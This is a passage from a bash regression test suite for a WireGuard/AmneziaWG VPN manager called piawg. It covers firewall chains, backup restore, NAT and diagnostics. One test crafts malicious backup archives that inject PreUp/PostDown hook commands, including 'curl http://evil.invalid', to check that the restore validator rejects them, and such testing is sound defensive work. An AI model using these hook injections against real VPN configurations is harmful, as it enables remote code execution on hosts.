  fail "C-1: piawg -d did not detect flushed IPv6 PIAWG_LAN_IN_awg0!"
fi
PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-teardown
python3 - "$C1_ST4" "$C1_ST6" << 'PY' || fail "C-1: teardown left PIAWG_LAN / PIAWG_LAN_IN chains or hooks behind"
import json, sys
for p in sys.argv[1:3]:
    f = json.load(open(p))["filter"]
    assert "PIAWG_LAN_awg0" not in f and "PIAWG_LAN_IN_awg0" not in f, f"Chains remained after teardown: {f}"
    for h in ("INPUT", "FORWARD", "DOCKER-USER"):
        for r in f.get(h, []):
            assert "PIAWG_LAN" not in r, f"Hook remained in {h}: {r}"
PY
pass "[LAN/Firewall] Enforce PIAWG_LAN_IN_<iface>, multicast blocks, DNAT --ctorigdst rules, DOCKER-USER ordering, and teardown"

# 45b. [C-2]: Strict restore hook/section validator & -force separation
C2_DIR="$TMP_ROOT/audit_c2"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$C2_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$C2_DIR" "$PIAWG_BIN" -bk >/dev/null
c2_clean_bk=$(ls -1 "$C2_DIR/backups"/piawg-backup-*.tgz | head -n 1)

python3 - "$c2_clean_bk" "$C2_DIR/backups" << 'PY'
import io, os, sys, tarfile

src_tgz, bdir = sys.argv[1:3]
with tarfile.open(src_tgz, "r:gz") as tf:
    members = [(m, tf.extractfile(m).read() if m.isfile() else None) for m in tf.getmembers()]

def write_mod(out_name, transform_fn):
    with tarfile.open(os.path.join(bdir, out_name), "w:gz") as out:
        for m, data in members:
            ti = tarfile.TarInfo(m.name)
            ti.type, ti.mode = m.type, m.mode
            if data is not None and m.name.endswith("awg0.conf"):
                new_b = transform_fn(data.decode("utf-8")).encode("utf-8")
                ti.size = len(new_b)
                out.addfile(ti, io.BytesIO(new_b))
            else:
                ti.size = m.size
                out.addfile(ti, io.BytesIO(data) if data is not None else None)

# 1. [Interface] = 1 section-confusion RCE bypass
write_mod("c2-iface-eq.tgz", lambda s: s + "\n[Interface] = 1\nPreUp = touch /tmp/c2_pwned\n")
# 2. PreUp hidden under [Peer]
write_mod("c2-peer-preup.tgz", lambda s: s + "\n[Peer]\nPublicKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\nAllowedIPs = 10.8.1.9/32\nPreUp = id\n")
# 3. Malicious PostDown under [Peer]
write_mod("c2-peer-postdown.tgz", lambda s: s + "\n[Peer]\nPublicKey = AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\nAllowedIPs = 10.8.1.9/32\nPostDown = curl http://evil.invalid\n")
# 4. SaveConfig = true anywhere in file
write_mod("c2-saveconfig.tgz", lambda s: s.replace("[Interface]\n", "[Interface]\nSaveConfig = true\n"))
# 5. Unknown [Bogus] section header
write_mod("c2-bogus-sec.tgz", lambda s: s + "\n[Bogus]\nFoo = bar\n")
PY

for c2_bad in c2-iface-eq.tgz c2-peer-preup.tgz c2-peer-postdown.tgz c2-saveconfig.tgz c2-bogus-sec.tgz; do
  if PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$C2_DIR" "$PIAWG_BIN" -rs "$c2_bad" -y &>/dev/null; then
    fail "C-2: piawg -rs accepted malicious archive '$c2_bad' without -force!"
  fi
  if PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="bridge" PIAWG_DIR="$C2_DIR" "$PIAWG_BIN" -rs "$c2_bad" -y -force &>/dev/null; then
    fail "C-2: piawg -rs -force bypassed hook/section RCE validator for '$c2_bad'!"
  fi
done
[[ ! -e "/tmp/c2_pwned" ]] || fail "C-2: PreUp payload executed!"

# Verify extract_interface_fingerprint directly rejects '[Interface] = 1' and '[Bogus]'
printf '[Interface]\nListenPort = 443\n[Interface] = 1\n' > "$TMP_ROOT/c2_bad_fp.conf"
if bash -c 'eval "$(awk "/^extract_interface_fingerprint\(\) \{/,/^\}/" "$1")"; extract_interface_fingerprint "$2"' _ "$PIAWG_BIN" "$TMP_ROOT/c2_bad_fp.conf" &>/dev/null; then
  fail "C-2: extract_interface_fingerprint accepted '[Interface] = 1'"
fi

# Verify -force STILL legitimately overrides network-mode mismatch on clean backup
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="bridge" PIAWG_DIR="$C2_DIR" "$PIAWG_BIN" -rs "$(basename "$c2_clean_bk")" -y -force >/dev/null || \
  fail "C-2: -force failed to override clean network-mode mismatch"
pass "[Security/Import] Enforce strict [Interface]/[Peer] validator, hook/SaveConfig scan, and -force RCE separation"

# 45c. [H-1]: Custom PIAWG_IFACE=wg0 persistence across legacy setupVars.conf sync, restore, compose & docs
H1_DIR="$TMP_ROOT/audit_h1"
H1_ST4="$TMP_ROOT/audit_h1_ipt4.json"
mkdir -p "$H1_DIR/keys" "$H1_DIR/configs"
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$H1_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$H1_DIR/keys/server_pub"
cat > "$H1_DIR/wg0.conf" << 'EOF'
[Interface]
Address = 10.8.1.1/24
ListenPort = 51820
MTU = 1280
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=
EOF
# Legacy setupVars.conf missing PIAWG_IFACE (or stale awg0)
cat > "$H1_DIR/setupVars.conf" << 'EOF'
PIAWG_HOST="wg0.example.com"
PIAWG_PORT="51820"
PIAWG_DNS1="1.1.1.1"
PIAWG_SUBNET="10.8.1"
EOF
chmod 600 "$H1_DIR/wg0.conf" "$H1_DIR/setupVars.conf"

SCOPE_IPT_STATE="$H1_ST4" PATH="$SCOPE_BIN:$PATH" PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_LAN_FIREWALL=1 \
  PIAWG_CLI_BIN="$PIAWG_BIN" PIAWG_IFACE="wg0" PIAWG_IPV6_BLOCK="0" PIAWG_DIR="$H1_DIR" REAL_AWG="$MOCK_AWG" \
  "$ENTRYPOINT_BIN" >/dev/null
grep -qx 'PIAWG_IFACE="wg0"' "$H1_DIR/setupVars.conf" || fail "H-1: sync_existing_setup_vars did not persist PIAWG_IFACE=wg0"
SCOPE_IPT_STATE="$H1_ST4" PATH="$SCOPE_BIN:$PATH" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 \
  PIAWG_DIR="$H1_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -lan -default deny -y >/dev/null
python3 -c 'import json, sys; f=json.load(open(sys.argv[1]))["filter"]; assert "PIAWG_LAN_wg0" in f and "PIAWG_LAN_IN_wg0" in f, f' "$H1_ST4" || \
  fail "H-1: CLI did not activate PIAWG_LAN_wg0 & PIAWG_LAN_IN_wg0 from persisted setupVars.conf"

# Backup wg0, strip PIAWG_IFACE from archived setupVars.conf, restore -> cmd_restore must re-persist PIAWG_IFACE="wg0"
PIAWG_TEST_DOCKER=1 PIAWG_DIR="$H1_DIR" "$PIAWG_BIN" -bk >/dev/null
h1_bk=$(ls -1 "$H1_DIR/backups"/piawg-backup-*.tgz | head -n 1)
python3 - "$h1_bk" "$H1_DIR/backups/h1-no-iface-sv.tgz" << 'PY'
import io, sys, tarfile
with tarfile.open(sys.argv[1], "r:gz") as zin, tarfile.open(sys.argv[2], "w:gz") as zout:
    for m in zin.getmembers():
        data = zin.extractfile(m).read() if m.isfile() else None
        ti = tarfile.TarInfo(m.name)
        ti.type, ti.mode = m.type, m.mode
        if data is not None and m.name.endswith("setupVars.conf"):
            lines = [l for l in data.decode().splitlines() if not l.startswith("PIAWG_IFACE=")]
            nb = ("\n".join(lines) + "\n").encode()
            ti.size = len(nb)
            zout.addfile(ti, io.BytesIO(nb))
        else:
            ti.size = m.size
            zout.addfile(ti, io.BytesIO(data) if data is not None else None)
PY
PIAWG_TEST_DOCKER=1 PIAWG_IFACE="wg0" PIAWG_DIR="$H1_DIR" "$PIAWG_BIN" -rs h1-no-iface-sv.tgz -y -force >/dev/null
grep -qx 'PIAWG_IFACE="wg0"' "$H1_DIR/setupVars.conf" || fail "H-1: cmd_restore did not persist PIAWG_IFACE=wg0 into setupVars.conf"
grep -q 'PIAWG_IFACE=\${PIAWG_IFACE:-awg0}' "$ROOT_DIR/docker-compose.yml" || fail "H-1: docker-compose.yml missing PIAWG_IFACE"
grep -q '^PIAWG_IFACE=awg0$' "$ROOT_DIR/docker/.env.example" || fail "H-1: docker/.env.example missing PIAWG_IFACE"
grep -q 'PIAWG_IFACE=\${PIAWG_IFACE:-awg0}' "$ROOT_DIR/README.md" || fail "H-1: README.md compose snippet missing PIAWG_IFACE"
pass "[Config/Iface] Persist custom PIAWG_IFACE=wg0 across entrypoint, restore, compose, .env.example, and README"

# 45d. [H-3]: Idempotent ip6tables PostUp/PostDown, legacy awg0.conf upgrade & multi-duplicate PostDown drain
H3_DIR="$TMP_ROOT/audit_h3"
H3_ST6="$TMP_ROOT/audit_h3_ipt6.json"
mkdir -p "$H3_DIR/keys" "$H3_DIR/configs"
echo "sPRIVATEKEY0000000000000000000000000000000=" > "$H3_DIR/keys/server_priv"
echo "sPUBLICKEY00000000000000000000000000000000=" > "$H3_DIR/keys/server_pub"
cat > "$H3_DIR/awg0.conf" << 'EOF'
[Interface]
Address = 10.8.1.1/24, fd00:10:8:1::1/64
ListenPort = 443
MTU = 1280
PrivateKey = sPRIVATEKEY0000000000000000000000000000000=
PostUp = ip6tables -I FORWARD 1 -i %i -j REJECT --reject-with icmp6-adm-prohibited
PostDown = ip6tables -D FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null || true
EOF
chmod 600 "$H3_DIR/awg0.conf"

PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_DIR="$H3_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q "^PostUp = ip6tables -w 5 -C FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null || ip6tables -w 5 -I FORWARD 1 -i %i -j REJECT --reject-with icmp6-adm-prohibited$" "$H3_DIR/awg0.conf" || \
  fail "H-3: sync_ipv6_block_conf did not upgrade legacy ip6tables PostUp"
grep -q "^PostDown = while ip6tables -w 5 -D FORWARD -i %i -j REJECT --reject-with icmp6-adm-prohibited 2>/dev/null; do :; done$" "$H3_DIR/awg0.conf" || \
  fail "H-3: sync_ipv6_block_conf did not upgrade legacy ip6tables PostDown"

# Simulate SIGKILL + repeated PostUp + pre-existing duplicate ip6tables rules -> PostUp adds 0 duplicates, PostDown drains all to 0
H3_BIN="$TMP_ROOT/audit_h3_bin"
mkdir -p "$H3_BIN"
cat > "$H3_BIN/ip6tables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$H3_ST6" exec "$SCOPE_BIN/iptables" "\$@"
EOF
chmod +x "$H3_BIN/ip6tables"
python3 -c 'import json, sys; json.dump({"filter":{"FORWARD":["-i awg0 -j REJECT --reject-with icmp6-adm-prohibited","-i awg0 -j REJECT --reject-with icmp6-adm-prohibited"]}}, open(sys.argv[1],"w"))' "$H3_ST6"
v6_up_cmd=$(awk -F'PostUp = ' '/^PostUp = ip6tables/{print $2; exit}' "$H3_DIR/awg0.conf")
v6_down_cmd=$(awk -F'PostDown = ' '/^PostDown = while ip6tables/{print $2; exit}' "$H3_DIR/awg0.conf")
PATH="$H3_BIN:$PATH" bash -c "${v6_up_cmd//%i/awg0}"
python3 -c 'import json, sys; assert len(json.load(open(sys.argv[1]))["filter"]["FORWARD"]) == 2' "$H3_ST6" || fail "H-3: PostUp added duplicate ip6tables rule"
PATH="$H3_BIN:$PATH" bash -c "${v6_down_cmd//%i/awg0}"
python3 -c 'import json, sys; assert json.load(open(sys.argv[1]))["filter"]["FORWARD"] == []' "$H3_ST6" || fail "H-3: PostDown did not drain all duplicate ip6tables rules"
pass "[IPv6/Firewall] Ensure idempotent ip6tables PostUp/PostDown, legacy config upgrade, and SIGKILL duplicate drain"

# 45e. [H-4]: macvlan/ipvlan rp_filter diagnostics in piawg -d & container --sysctl docs
touch "$IPV_STATE/ctscrub0"
rp_fail_dbg=$(
  PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="macvlan_ct" \
  MOCK_RP_ALL="1" MOCK_RP_CT1="0" MOCK_RP_EGRESS="0" \
  PIAWG_DIR="$MACV_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -d 2>&1
) && fail "H-4: piawg -d should exit non-zero when effective ctscrub1 rp_filter=1 (all=1, ctscrub1=0)"
echo "$rp_fail_dbg" | grep -q "Strict rp_filter=1 active on macvlan scrubber (all=1, ctscrub1=0, eth0=0)" || \
  fail "H-4: piawg -d missing FAIL message for rp_filter=1: $rp_fail_dbg"
echo "$rp_fail_dbg" | grep -q -- "--sysctl net.ipv4.conf.all.rp_filter=0 --sysctl net.ipv4.conf.default.rp_filter=0" || \
  fail "H-4: piawg -d missing container --sysctl remediation: $rp_fail_dbg"

rp_warn_dbg=$(
  PATH="$IPV_BIN:$PATH" IPV_STATE_DIR="$IPV_STATE" IPV_LOG="$IPV_LOG" MOCK_MODE="macvlan_ct" \
  MOCK_RP_ALL="0" MOCK_RP_CT1="0" MOCK_RP_EGRESS="1" \
  PIAWG_DIR="$MACV_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -d 2>&1 || true
)
echo "$rp_warn_dbg" | grep -q "Strict rp_filter=1 detected (all=0, ctscrub1=0, eth0=1)" || \
  fail "H-4: piawg -d missing WARN message when egress_dev rp_filter=1: $rp_warn_dbg"
rm -f "$IPV_STATE/ctscrub0"
grep -q -- "--sysctl net.ipv4.conf.all.rp_filter=0 --sysctl net.ipv4.conf.default.rp_filter=0" "$ROOT_DIR/README.md" || \
  fail "H-4: README.md missing container rp_filter --sysctl guidance"
pass "[Diagnostics/Network] Detect macvlan/ipvlan rp_filter=1 FAIL/WARN in piawg -d and verify --sysctl docs"

# 45f. [M-1]: Atomic lan-access.conf rollback on firewall failure & strict IPv6 ULA error propagation
M1_DIR="$TMP_ROOT/audit_m1"
M1_BIN="$TMP_ROOT/audit_m1_bin"
M1_ST4="$TMP_ROOT/audit_m1_ipt4.json"
M1_ST6="$TMP_ROOT/audit_m1_ipt6.json"
mkdir -p "$M1_BIN"
cp "$C1_BIN/"* "$M1_BIN/"
cat > "$M1_BIN/iptables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$M1_ST4" exec "$M1_BIN/iptables.impl" "\$@"
EOF
cat > "$M1_BIN/iptables-restore" << EOF
#!/bin/bash
[[ "\${MOCK_FAIL_V4_RESTORE:-0}" == "1" ]] && { echo "mock v4 restore failure" >&2; exit 1; }
SCOPE_IPT_STATE="$M1_ST4" exec "$M1_BIN/iptables-restore.impl" "\$@"
EOF
cat > "$M1_BIN/ip6tables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$M1_ST6" exec "$M1_BIN/iptables.impl" "\$@"
EOF
cat > "$M1_BIN/ip6tables-restore" << EOF
#!/bin/bash
[[ "\${MOCK_FAIL_V6_RESTORE:-0}" == "1" ]] && { echo "mock v6 restore failure" >&2; exit 1; }
SCOPE_IPT_STATE="$M1_ST6" exec "$M1_BIN/iptables-restore.impl" "\$@"
EOF
chmod +x "$M1_BIN/iptables" "$M1_BIN/iptables-restore" "$M1_BIN/ip6tables" "$M1_BIN/ip6tables-restore"

PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M1_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="1" \
  REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PATH="$M1_BIN:$PATH" PIAWG_DIR="$M1_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -a -n m1peer -y >/dev/null
cp "$M1_DIR/lan-access.conf" "$TMP_ROOT/m1_lan_before"

# Simulate ip6tables-restore failure on active ULA server during 'piawg -lan -allow': must fail, surface v6 error, and roll back lan-access.conf!
if m1_err=$(MOCK_FAIL_V6_RESTORE=1 PATH="$M1_BIN:$PATH" PIAWG_DIR="$M1_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -lan -allow m1peer 192.168.1.88:443/tcp 2>&1); then
  fail "M-1: piawg -lan -allow succeeded despite ip6tables-restore failure on active ULA config!"
fi
echo "$m1_err" | grep -q "mock v6 restore failure" || fail "M-1: ip6tables-restore stderr was swallowed: $m1_err"
echo "$m1_err" | grep -q "rolled back" || fail "M-1: missing rollback error message: $m1_err"
diff -u "$TMP_ROOT/m1_lan_before" "$M1_DIR/lan-access.conf" || fail "M-1: lan-access.conf was not rolled back after ip6tables-restore failure!"

# Simulate iptables-restore failure during 'piawg -lan -full': must also roll back lan-access.conf
if MOCK_FAIL_V4_RESTORE=1 PATH="$M1_BIN:$PATH" PIAWG_DIR="$M1_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -lan -full m1peer &>/dev/null; then
  fail "M-1: piawg -lan -full succeeded despite iptables-restore failure!"
fi
diff -u "$TMP_ROOT/m1_lan_before" "$M1_DIR/lan-access.conf" || fail "M-1: lan-access.conf was not rolled back after iptables-restore failure!"

# Verify cmd_restore & rebuild_awg_iface (-obfs) do NOT swallow apply_lan_firewall failure when ULA is active
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M1_DIR" "$PIAWG_BIN" -bk >/dev/null
m1_bk=$(ls -1 "$M1_DIR/backups"/piawg-backup-*.tgz | head -n 1)
if MOCK_FAIL_V6_RESTORE=1 PATH="$M1_BIN:$PATH" PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$M1_DIR" REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -rs "$(basename "$m1_bk")" -y &>/dev/null; then
  fail "M-1: cmd_restore swallowed apply_lan_firewall failure!"
fi
cp "$OBFS_BIN/awg-quick" "$M1_BIN/awg-quick"
if MOCK_FAIL_V6_RESTORE=1 PATH="$M1_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_TEST_DOCKER=1 PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$M1_DIR" REAL_AWG="$OBFS_BIN/awg" AWG_QUICK="$M1_BIN/awg-quick" "$PIAWG_BIN" -obfs 3.1 -y &>/dev/null; then
  fail "M-1: rebuild_awg_iface (-obfs) swallowed apply_lan_firewall failure!"
fi
pass "[LAN/Atomic] Roll back lan-access.conf atomically and propagate IPv6 ULA errors in -lan, -rs, and -obfs"

# 45g. [M-3]: Multi-NIC PIAWG_EGRESS_DEV=br0,br1, host '! -o %i' vs bridge/macvlan '-o <dev>', and pre-overwrite restore PostDown teardown
M3_HOST_DIR="$TMP_ROOT/audit_m3_host"
M3_BR_DIR="$TMP_ROOT/audit_m3_bridge"
M3_MULTI_DIR="$TMP_ROOT/audit_m3_multi"

# Unset PIAWG_EGRESS_DEV: host -> '! -o %i', bridge -> '-o eth0'
env -u PIAWG_EGRESS_DEV PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M3_HOST_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-s 10.8.1.0/24 ! -o %i -j MASQUERADE" "$M3_HOST_DIR/awg0.conf" || fail "M-3: host mode did not emit '! -o %i -j MASQUERADE'"

MOCK_BR_IP="$TMP_ROOT/mock_br_ip"
mkdir -p "$MOCK_BR_IP"
printf '#!/bin/bash\n[[ "$1" == "route" ]] && echo "default via 172.17.0.1 dev eth0"\nexit 0\n' > "$MOCK_BR_IP/ip"
chmod +x "$MOCK_BR_IP/ip"
PATH="$MOCK_BR_IP:$PATH" env -u PIAWG_EGRESS_DEV PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="bridge" PIAWG_DIR="$M3_BR_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-s 10.8.1.0/24 -o eth0 -j MASQUERADE" "$M3_BR_DIR/awg0.conf" || fail "M-3: bridge mode did not keep '-o eth0 -j MASQUERADE'"

# Comma-separated PIAWG_EGRESS_DEV="br0, br1" -> emits scoped -o br0 and -o br1 MASQUERADE rules, verified by piawg -d
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_EGRESS_DEV="br0, br1" PIAWG_DIR="$M3_MULTI_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
grep -q -- "-s 10.8.1.0/24 -o br0 -j MASQUERADE" "$M3_MULTI_DIR/awg0.conf" || fail "M-3: missing -o br0 MASQUERADE"
grep -q -- "-s 10.8.1.0/24 -o br1 -j MASQUERADE" "$M3_MULTI_DIR/awg0.conf" || fail "M-3: missing -o br1 MASQUERADE"

M3_ST="$TMP_ROOT/audit_m3_ipt.json"
SCOPE_IPT_STATE="$M3_ST" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$M3_MULTI_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
while IFS= read -r _ml; do
  _mc="${_ml#*=}"; _mc="${_mc//%i/awg0}"
  SCOPE_IPT_STATE="$M3_ST" PATH="$SCOPE_BIN:$PATH" bash -c "$_mc"
done < <(grep -E '^PostUp[[:space:]]*=' "$M3_MULTI_DIR/awg0.conf")
SCOPE_IPT_STATE="$M3_ST" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$M3_MULTI_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
cp "$M3_MULTI_DIR/awg0.conf" "$OBFS_LIVE_CONF"
m3_dbg_ok=$(SCOPE_IPT_STATE="$M3_ST" PATH="$SCOPE_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$M3_MULTI_DIR" REAL_AWG="$SCOPE_BIN/awg" "$PIAWG_BIN" -d 2>&1) || \
  fail "M-3: piawg -d failed with multi-NIC br0,br1 NAT: $m3_dbg_ok"
echo "$m3_dbg_ok" | grep -q "egress=br0,br1" || fail "M-3: piawg -d did not report egress=br0,br1: $m3_dbg_ok"

# Deleting br1's MASQUERADE rule must cause piawg -d to flag incomplete multi-NIC NAT
SCOPE_IPT_STATE="$M3_ST" "$SCOPE_BIN/iptables" -t nat -D POSTROUTING -s 10.8.1.0/24 -o br1 -j MASQUERADE
if SCOPE_IPT_STATE="$M3_ST" PATH="$SCOPE_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$M3_MULTI_DIR" REAL_AWG="$SCOPE_BIN/awg" "$PIAWG_BIN" -d &>/dev/null; then
  fail "M-3: piawg -d did not fail when br1 MASQUERADE rule was missing!"
fi

# Pre-overwrite restore PostDown teardown: create a 10.99.0.0/24 backup, restore onto running 10.8.1.0/24 host -> old 10.8.1.0/24 NAT rules must be torn down BEFORE $CONF overwrite!
M3_SUB99_DIR="$TMP_ROOT/audit_m3_sub99"
env -u PIAWG_EGRESS_DEV PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_SUBNET="10.99.0" PIAWG_DIR="$M3_SUB99_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$M3_SUB99_DIR" "$PIAWG_BIN" -bk >/dev/null
sub99_bk=$(ls -1 "$M3_SUB99_DIR/backups"/piawg-backup-*.tgz | head -n 1)

M3_RS_ST="$TMP_ROOT/audit_m3_rs_ipt.json"
SCOPE_IPT_STATE="$M3_RS_ST" PATH="$SCOPE_BIN:$PATH" PIAWG_DIR="$M3_HOST_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
while IFS= read -r _hl; do
  _hc="${_hl#*=}"; _hc="${_hc//%i/awg0}"
  SCOPE_IPT_STATE="$M3_RS_ST" PATH="$SCOPE_BIN:$PATH" bash -c "$_hc"
done < <(grep -E '^PostUp[[:space:]]*=' "$M3_HOST_DIR/awg0.conf")
python3 -c 'import json, sys; assert "-s 10.8.1.0/24 ! -o awg0 -j MASQUERADE" in json.load(open(sys.argv[1]))["nat"]["POSTROUTING"]' "$M3_RS_ST" || \
  fail "M-3: initial 10.8.1.0/24 host MASQUERADE rule missing before restore"

mkdir -p "$M3_HOST_DIR/backups"
cp "$sub99_bk" "$M3_HOST_DIR/backups/sub99.tgz"
SCOPE_IPT_STATE="$M3_RS_ST" PATH="$SCOPE_BIN:$PATH" PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" \
  PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 PIAWG_DIR="$M3_HOST_DIR" REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -rs sub99.tgz -y >/dev/null

python3 - "$M3_RS_ST" << 'PY' || fail "M-3: old 10.8.1.0/24 rules orphaned after subnet-changing restore"
import json, sys
st = json.load(open(sys.argv[1]))
for r in st["nat"].get("POSTROUTING", []):
    assert "10.8.1.0/24" not in r, f"Orphaned 10.8.1.0/24 NAT rule remained: {r}"
PY
pass "[Firewall/Egress] Support multi-NIC PIAWG_EGRESS_DEV, host '! -o %i' MASQUERADE, and pre-overwrite restore PostDown"

# ==============================================================================
# 46. LAN/CLI/Hardening: PIAWG_LAN_BYPASS private nets (M-4), non-TTY exits, lock ordering, pager & permissions
# ==============================================================================

# [M-4] Merge PIAWG_LAN_BYPASS non-RFC1918 CIDRs into get_private_v4_nets()
M4_DIR="$TMP_ROOT/audit_m4"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_TEST_NET_MODE="host" PIAWG_LAN_BYPASS="198.51.100.0/24" \
  PIAWG_DIR="$M4_DIR" PIAWG_HOST="vpn.example.com" PIAWG_IPV6_BLOCK="0" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m4wan -y >/dev/null
PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -a m4allow -y >/dev/null
PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -default deny -y >/dev/null

# Non-RFC1918 bypass subnet must be accepted by piawg -lan -allow
PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -allow m4allow 198.51.100.50:443/tcp >/dev/null || \
  fail "M-4: piawg -lan -allow rejected target inside PIAWG_LAN_BYPASS (198.51.100.50:443/tcp)"
# Unrelated public IP must still be rejected
if PIAWG_DIR="$M4_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 "$PIAWG_BIN" -lan -allow m4allow 8.8.8.8 &>/dev/null; then
  fail "M-4: piawg -lan -allow unexpectedly accepted public IP 8.8.8.8"
fi
# Applying LAN firewall must emit DROP rules for 198.51.100.0/24 so WAN-only clients are blocked
M4_ST="$TMP_ROOT/audit_m4_ipt.json"
